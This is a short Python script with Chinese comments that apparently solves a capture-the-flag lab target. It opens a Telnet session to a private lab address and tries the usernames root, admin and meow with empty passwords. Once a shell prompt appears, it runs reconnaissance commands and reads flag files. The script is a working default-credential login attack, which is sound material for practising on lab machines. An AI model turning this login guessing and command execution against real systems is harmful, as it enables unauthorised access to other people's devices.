#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
最简单的Telnet连接测试
"""

import socket
import time

def simple_telnet(host, port):
    """最简单的Telnet交互"""
    print(f"连接到 {host}:{port}...")
    
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(30)
    s.connect((host, port))
    print("连接成功!\n")
    
    # 设置为非阻塞模式
    s.setblocking(False)
    
    def send_and_receive(data, wait=2):
        """发送数据并接收响应"""
        if data:
            s.send(data.encode() + b'\r\n')
            print(f">>> 发送: {data}")
        
        time.sleep(wait)
        
        response = b''
        try:
            while True:
                chunk = s.recv(4096)
                if not chunk:
                    break
                response += chunk
        except BlockingIOError:
            pass
        
        if response:
            text = response.decode('utf-8', errors='ignore')
            print(f"<<< 接收:\n{text}")
            return text
        return ""
    
    # 初始接收
    print("=" * 60)
    print("初始数据:")
    print("=" * 60)
    send_and_receive("", wait=3)
    
    # 尝试不同的用户名
    usernames = ["root", "admin", "meow"]
    
    for username in usernames:
        print("\n" + "=" * 60)
        print(f"尝试用户名: {username}")
        print("=" * 60)
        
        # 发送用户名
        response = send_and_receive(username, wait=2)
        
        # 发送空密码
        response = send_and_receive("", wait=3)
        
        # 检查是否成功
        if any(indicator in response for indicator in ['$', '#', '@', 'welcome', 'Welcome']):
            print(f"\n[+] 可能登录成功!")
            
            # 尝试执行命令
            print("\n" + "=" * 60)
            print("执行命令:")
            print("=" * 60)
            
            commands = ["whoami", "id", "pwd", "ls -la", "cat flag.txt", "cat /root/flag.txt"]
            
            for cmd in commands:
                print(f"\n>>> 命令: {cmd}")
                send_and_receive(cmd, wait=2)
            
            break
    
    s.close()

if __name__ == "__main__":
    try:
        simple_telnet("10.129.98.72", 23)
    except Exception as e:
        print(f"错误: {e}")
        import traceback
        traceback.print_exc()
